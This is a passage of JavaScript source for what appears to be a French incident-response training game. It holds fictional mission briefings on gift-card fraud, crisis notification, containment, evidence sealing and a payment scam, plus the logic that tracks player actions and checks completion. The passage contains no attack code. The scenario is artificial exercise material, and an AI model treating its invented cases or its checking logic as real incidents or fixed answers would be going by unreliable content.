  d4c: { n: [4], from: 'sofiane', t: 'La liste effacée', b: pp('Le programme tenait une liste de codes dans <code>/var/tmp/.cs</code>. Elle est effacée, et ext4 ne garde pas l\'adresse des blocs d\'un fichier effacé.', 'Les blocs, eux, n\'ont pas tous été réécrits. Un code ressemble à <code>AUR-1A2B-3C4D</code>. Sonia a besoin de la liste complète, sans doublon, triée.') },
  // mission 5
  d5a: { n: [5], from: 'karim', t: 'La vieille fiche', b: pp('La fiche actuelle tient en une ligne : « En cas d\'incident, prévenir tout le monde par la messagerie. » Lundi, elle a failli prévenir Séverin.', 'Écris-en une vraie : sept destinataires, un moment, une voix, un canal, et la phrase qui l\'impose. Séverin lit la boîte partagée des cartes : la messagerie habituelle n\'est plus un canal sûr.'), ph: [['k1', 'En cas d\'incident, prévenir tout le monde par la messagerie.']] },
  d5b: { n: [5], from: 'gerard', t: 'Ce que j\'attends', b: pp('Je signe les plaintes, je ne lis pas les journaux.'), ph: [['e1', 'Dès que l\'incident est déclaré, Karim me l\'apprend de vive voix.'], ['e7', 'Une plainte engage Aurora : elle porte ma signature, une fois ma décision prise.'], ['e8', 'Je réponds aussi le dimanche, si cela en vaut la peine.']] },
  d5c: { n: [5], from: 'nora', t: 'Pour les données', b: pp('Le délai de notification court quand Aurora prend connaissance de la violation. C\'est moi qui l\'évalue.'), ph: [['e2', 'Dès que des données sont peut-être touchées, Marion m\'ouvre le dossier de crise. Pas de résumé, les pièces.'], ['e9', 'Un salarié visé garde des droits sur ses propres données.']] },
  d5d: { n: [5], from: 'amandine', t: 'Quand un salarié est visé', b: pp('Un nom qui circule ne se rattrape pas.'), ph: [['e3', 'Si un salarié est visé, Marion me parle directement, à moi seule. Rien par écrit.'], ['e5', 'Le salarié l\'apprendra de ma bouche, en face, quand les preuves seront à l\'abri.'], ['e10', 'Julie prépare la paie : elle n\'a pas à connaître ces dossiers.']] },
  d5e: { n: [5], from: 'avocate', t: 'Mes deux conditions', b: pp('Je préfère un appel trop court à un courrier trop long.'), ph: [['e4', 'Gérard ou Karim m\'appelle dès qu\'un salarié est visé, donc avant tout entretien.'], ['e6', 'L\'accès utilisé est celui de Cadoline : pas un mot avant que les preuves soient à l\'abri. Ensuite, Karim écrit en recommandé, comme au contrat.'], ['e11', 'Un prestataire prévenu trop tôt fait le ménage, parfois de bonne foi.']] },
  // mission 6
  d6a: { n: [6], from: 'karim', t: 'Dix heures', b: pp('Dimanche, c\'est la fête des Mères. Sonia veut vendre des cartes dès <b>10 h</b>. Il est 9 h.', 'srv-carte02 est neuf. Le logiciel est installé avec les réglages de l\'éditeur, ceux qui nous ont coûté 6 100 euros. Le service est arrêté.', 'Chaque démarrage prend un quart d\'heure : il recharge tout le catalogue.') },
  d6b: { n: [6], from: 'marion', t: 'Limiter, corriger, rétablir', b: pp('<b>Limiter.</b> Les codes volés encore valables sont inutilisables, et eux seuls. Rien ne sort vers <code>198.51.100.61</code>.', '<b>Corriger.</b> Une carte ne naît plus sans paiement. Un jeton volé ne sert plus ailleurs que sur son poste, et meurt après la journée de travail : elle dure dix heures, je n\'accepte pas plus de douze.', '<b>Corriger encore.</b> La clé que Cadoline ne reconnaît pas s\'en va, l\'autre reste. Entre deux rendez-vous, leur compte est verrouillé et expiré. Les jetons ne sont lisibles que par le service.', '<b>Rétablir.</b> Le service rouvre après des essais, pas avant.') },
  d6c: { n: [6], from: 'sonia', t: 'Deux clientes au téléphone', b: pp('Deux personnes ont payé leur carte, et leur code figure dans la liste de l\'intrus. Il a dû recopier des cartes existantes. Ne les bloquez pas, elles sont dans <code>ventes.csv</code>.', 'Le samedi de la fête des Mères, nous vendons jusqu\'à <b>quatorze</b> cartes par heure. Au-dessus de <b>vingt</b>, ce n\'est pas nous.') },
  d6d: { n: [6], from: 'lea', t: 'Le journal d\'incident', b: pp('<code>/srv/incident/journal.csv</code>, une ligne par geste : <code>heure;phase;fait</code>. Les phases portent leur nom anglais, sans accent : detection, response, mitigation, reporting, recovery, remediation.', 'Dans le fait, cite le fichier ou la commande. Trois lignes au moins : une pour ce qui limite, une pour ce qui corrige, une pour ce qui rétablit.') },
  // mission 7
  d7a: { n: [7], from: 'marion', t: 'Avant de remettre le dossier', b: pp('Gérard a décidé de porter plainte. La capitaine Rouvier vient chercher le dossier à 10 h.', 'Relis chaque scellé. Un scellé peut être <code>intacte</code>, <code>alteree</code> (son contenu a changé) ou en <code>rupture</code> (on ne sait plus qui l\'avait). Écris <code>/srv/travail/constats.csv</code> : <code>piece;verdict;preuve</code>.', 'La preuve est soit <code>empreinte</code>, soit une ligne : <code>registre:08</code> ou <code>coffre:03</code>. Une seule preuve par pièce.') },
  d7b: { n: [7], from: 'avocate', t: 'On ne cache rien', b: pp('Une pièce abîmée se signale. Elle ne se remplace pas, elle ne se retire pas.', 'Si l\'original existe ailleurs, faites-en une nouvelle pièce, avec son propre numéro et sa propre histoire. Ne touchez ni à l\'ancienne, ni à la première liste d\'empreintes.') },
  d7c: { n: [7], from: 'rouvier', t: 'Ce que j\'emporte', b: pp('Une archive unique, <code>/srv/remise/2027-014.tar</code>, et son empreinte dans <code>/srv/remise/2027-014.tar.sha256</code>.', 'J\'y attends toutes les pièces, même mauvaises, les listes d\'empreintes, le registre, le relevé du coffre et vos constats.') },
  // mission 8
  d8a: { n: [8], from: 'maud', t: 'J\'ai payé', b: pp('À 14 h 10, j\'ai viré 48 200 euros à Textiles Morvan, sur un nouveau RIB. Le courriel venait bien de la boîte de Thomas.', 'À 15 h, Textiles Morvan m\'a dit n\'avoir jamais changé de banque.'), ph: [['x5', 'Une série de paiements part à 16 h, avec trois autres fournisseurs.']] },
  d8b: { n: [8], from: 'quentin', t: 'Où en sont les traces', b: pp('Il est 15 h 20. Pièces dans <code>/srv/scelles/2027-021</code>, sur prv01.'), ph: [['x3', 'J\'ai exporté et scellé les journaux Entra et proxy à 15 h.'], ['x2', 'Le téléphone de Thomas est éteint depuis vendredi soir : aucune localisation possible.'], ['x6', 'La session ouverte ailleurs relève la boîte à chaque heure, à la minute 45.'], ['x7', 'L\'hébergeur de la fausse page la retirera à 15 h 55. Il a déjà reçu trois plaintes.']] },
  d8c: { n: [8], from: 'avocate', t: 'Mes consignes', b: pp('Je suis joignable à 17 h.'), ph: [['x1', 'Pas d\'entretien avec Thomas avant mon appel.'], ['x8', 'Aucune promesse écrite à Textiles Morvan.'], ['x9', 'À une autorité, on envoie ce qu\'elle demande, pas toute une boîte.']] },
  d8d: { n: [8], from: 'claire', t: 'La banque, et les suites', b: pp('Le service rappel de la banque ferme à 15 h 30. Son numéro est dans le contrat, au coffre. J\'ai mis dix minutes à le retrouver.', 'Pour les suites, je peux libérer deux demi-journées et demie. Chacun reste dans son métier : j\'écris les règles de paiement, Quentin tient l\'accès conditionnel, Sofiane tient les alertes, Léa tient la fiche d\'astreinte.'), ph: [['x10', 'Nora prend le train de 16 h, et sera injoignable jusqu\'à demain.']] },
  d8e: { n: [8], from: 'rouvier', t: 'Mardi, après la plainte', b: pp('Votre plainte est enregistrée. Deux demandes : ne répondez plus au fraudeur, et gardez la boîte de Thomas telle qu\'elle est.', 'Je vous dirai ce dont j\'ai besoin. Votre remise en service continue, à condition de m\'en parler avant.') },
};
X.docsOf = n => keys(X.DOCS).filter(k => X.DOCS[k].n.includes(n)).map(id => ({ id, ...X.DOCS[id] }));
X.phrases = n => X.docsOf(n).flatMap(z => z.ph || []);
// ce que la phrase citée ne prouve pas
X.phNo = (L, s, p) => { const P = X.PLAN[L.n]; if (!P.skip[s]) return 'Cette trace disparaît aujourd\'hui. Aucune phrase ne permet de la laisser.'; return !p ? 'Il manque la phrase qui permet de laisser cette trace.' : P.skip[s].includes(p) ? '' : 'Cette phrase est vraie, mais elle ne dit pas pourquoi cette trace-là peut attendre.'; };

const work = L => L.w || err('Rien à remplir en console dans cette mission : tout se passe au terminal.');
const one = (v, set, m) => { if (v !== '' && !Object.prototype.hasOwnProperty.call(set, v)) err(m || 'Choix inconnu.'); return v; };
const A = {
  read: (L, a) => { if (X.DOCS[a.id] && X.DOCS[a.id].n.includes(L.n)) L.rd[a.id] = 1; },
  ph: (L, a) => { const W = work(L).ph || err('Pas de phases à juger ici.'), z = W[one(a.p, X.PH)] = W[a.p] || { v: '', l: '' }; if (a.v !== undefined) z.v = one(a.v, X.VERD); if (a.l !== undefined) z.l = one(a.l, X.LOG1); },
  rx: (L, a) => { const W = work(L).rx || err('Pas de suites à choisir ici.'), R = X.RX[L.n]; one(a.k, R.acts); if (a.on === 0) { delete W[a.k]; return; } if (a.on === 1) { if (!W[a.k]) W[a.k] = { g: '', w: '' }; return; } const z = W[a.k] || err('Retiens d\'abord cette action.'); if (a.g !== undefined) z.g = one(a.g, R.gaps); if (a.w !== undefined) z.w = one(a.w, R.who || {}); },
  add: (L, a) => { const W = work(L), P = X.PLAN[L.n] || err('Pas de plan ici.'), z = P.src[a.s] || err('Trace inconnue.'); one(a.m, z[2]); if (W.q.some(q => q[0] === a.s)) err('Cette trace est déjà dans le plan. Retire-la pour changer de méthode.'); W.q.push([a.s, a.m]); delete W.sk[a.s]; },
  del: (L, a) => { const W = work(L); W.q = W.q.filter(q => q[0] !== a.s); }, move: (L, a) => { const Q = work(L).q, i = Q.findIndex(q => q[0] === a.s), j = i + (+a.d); if (i < 0 || j < 0 || j >= Q.length) return; [Q[i], Q[j]] = [Q[j], Q[i]]; },
  skip: (L, a) => { const W = work(L); one(a.s, X.PLAN[L.n].src); if (W.q.some(q => q[0] === a.s)) err('Cette trace est dans le plan.'); if (a.p) W.sk[a.s] = X.phrases(L.n).some(p => p[0] === a.p) ? a.p : err('Phrase inconnue.'); else delete W.sk[a.s]; },
  pub: (L, a) => { const W = work(L).pub || err('Pas de fiche à écrire ici.'), z = W[one(a.k, X.PUB)] = W[a.k] || { t: '', w: '', c: '', p: '' }; if (a.t !== undefined) z.t = one(a.t, X.TRG); if (a.w !== undefined) z.w = one(a.w, X.SPK); if (a.c !== undefined) z.c = one(a.c, X.CAN); if (a.p !== undefined) z.p = a.p === '' || X.phrases(L.n).some(p => p[0] === a.p) ? a.p : err('Phrase inconnue.'); },
  hy: (L, a) => { const W = work(L).hy || err('Pas d\'hypothèses ici.'); one(a.p, X.HP); one(a.h, X.HY); const z = W[a.p] = W[a.p] || {}; z[a.h] = a.v === '-' ? '-' : a.v === '+' ? '+' : err('Choix inconnu.'); }, hc: (L, a) => { work(L).hc = one(a.v, X.HY); }, hs: (L, a) => { work(L).hs = one(a.v, X.HS); },
  mo: (L, a) => { const W = work(L).mo || err('Pas de moments à juger ici.'), z = W[one(a.k, X.MO)] = W[a.k] || { t: '', w: '', g: '' }; if (a.t !== undefined) z.t = one(a.t, X.TY); if (a.w !== undefined) z.w = one(a.w, X.LD); if (a.g !== undefined) z.g = one(a.g, X.GS); },
  rendre: L => { const m = X.missing(L); if (m.length) err('Pas encore : ' + m.join(' ; ') + '.'); L.fin = X.sig(L); },
  // bancs
  bph: (L, a) => { L.be.ph = one(a.v, X.PH); L.be.phs = [...new Set((L.be.phs || []).concat(a.v))]; }, bmove: (L, a) => { const Q = L.be.q, i = Q.indexOf(a.s), j = i + (+a.d); if (i < 0 || j < 0 || j >= Q.length) return; [Q[i], Q[j]] = [Q[j], Q[i]]; L.be.ran = ''; }, bplay: L => { L.be.ran = L.be.q.join(); },
  bfil: (L, a) => { one(a.k, X.FIL); L.be.fil[a.k] = !L.be.fil[a.k]; }, brec: (L, a) => { one(a.k, X.REC); L.be.rec[a.k] = !L.be.rec[a.k]; }, bart: (L, a) => { if (a.f !== undefined) L.be.af = a.f; if (a.v !== undefined) L.be.art = one(a.v, X.ART); },
  bclk: (L, a) => { const c = L.be.clk; if (a.t !== undefined) { const m = /^(\d\d?):(\d\d)$/.exec(a.t); if (!m || +m[1] > 23 || +m[2] > 59) err('Heure attendue : HH:MM.'); c.h = +m[1]; c.m = +m[2]; } if (a.z !== undefined) c.z = +a.z; if (a.s !== undefined) c.s = Math.max(-30, Math.min(30, Math.round(+a.s) || 0)); }, bty: (L, a) => { L.be.ty = one(a.v, X.TY); }, bho: (L, a) => { if (!(a.p in X.HP)) err('Pièce inconnue.'); L.be.ho = a.p; },
};
X.act = (L, op, a = {}) => { const fn = Object.prototype.hasOwnProperty.call(A, op) && A[op]; if (!fn) err('Action inconnue : ' + op); return fn(L, a); };
X.sig = L => JSON.stringify(L.w);
X.done = L => !!L.w && !!L.fin && L.fin === X.sig(L);
// ce qui reste à remplir : dit où, jamais si c'est juste
X.missing = L => {
  const W = work(L), o = [], P = X.PLAN[L.n]; if (W.ph) { const n = X.PHO.filter(p => !(W.ph[p] && W.ph[p].v && W.ph[p].l)).length; if (n) o.push(`${n} phase${n > 1 ? 's' : ''} sans verdict ou sans ligne`); }
  if (P) { const n = keys(P.src).filter(s => !W.q.some(q => q[0] === s) && !W.sk[s]).length; if (n) o.push(`${n} élément${n > 1 ? 's' : ''} ni prévu${n > 1 ? 's' : ''} ni laissé${n > 1 ? 's' : ''}`); if (!W.q.length) o.push('un plan vide'); }
  if (W.pub) { const n = X.PUBO.filter(k => !(W.pub[k] && W.pub[k].t && W.pub[k].w && W.pub[k].c && W.pub[k].p)).length; if (n) o.push(`${n} destinataire${n > 1 ? 's' : ''} sans règle complète`); }
  if (W.hy) { if (keys(X.HP).some(p => keys(X.HY).some(h => !(W.hy[p] || {})[h])) || !W.hc || !W.hs) o.push('des hypothèses sans conclusion'); } if (W.mo) { const n = keys(X.MO).filter(k => !(W.mo[k] && W.mo[k].t && W.mo[k].w && W.mo[k].g)).length; if (n) o.push(`${n} moment${n > 1 ? 's' : ''} de l'enquête à décider`); }
  if (W.rx) { const R = X.RX[L.n], l = keys(W.rx); if (!l.length) o.push('aucune suite retenue'); else if (l.some(k => !W.rx[k].g || (R.who && !W.rx[k].w))) o.push('une suite sans faille ou sans responsable'); if (X.rxCost(L) > R.cap) o.push('trop de demi-journées'); }
  return o;
};
const W0 = n => n === 1 ? { ph: {}, rx: {} } : n === 3 ? { q: [], sk: {} } : n === 5 ? { pub: {} } : n === 8 ? { q: [], sk: {}, hy: {}, hc: '', hs: '', mo: {}, rx: {} } : null;
const boot = y => { if (y) keys(y.svc).forEach(k => { y.svc[k].ld = (y.fs[S.unitFile(k)] || {}).c || ''; }); return y; };
X.createLab = spec => { const n = (spec && spec.n) || 1; return { v: 1, n, day: X.DAYS[n], ui: { route: (spec && spec.route) || 'home' }, rd: {}, w: W0(n), fin: '', R: {}, ev: [], sys: boot(X.SYS[n] ? X.SYS[n]() : null), be: { ph: '', phs: [], q: ['dis', 'jou', 'mem', 'cen', 'tmp', 'pro', 'con'], ran: '', fil: { reg: false, emp: true, cof: false, cop: false }, rec: { per: true, dro: false, int: false, ori: false }, af: '', art: '', clk: { h: 9, m: 0, z: 0, s: 0 }, ty: '', ho: '' } }; };
X.snapshot = L => JSON.stringify({ ...L, R: {} });
X.restore = (spec, snap) => { const L = typeof snap === 'string' ? JSON.parse(snap) : clone(snap); if (!L || L.v !== 1 || !L.be) throw new Error('Sauvegarde illisible'); return L; };
X.api = { act: X.act, S };
})(typeof window !== 'undefined' ? window : globalThis);
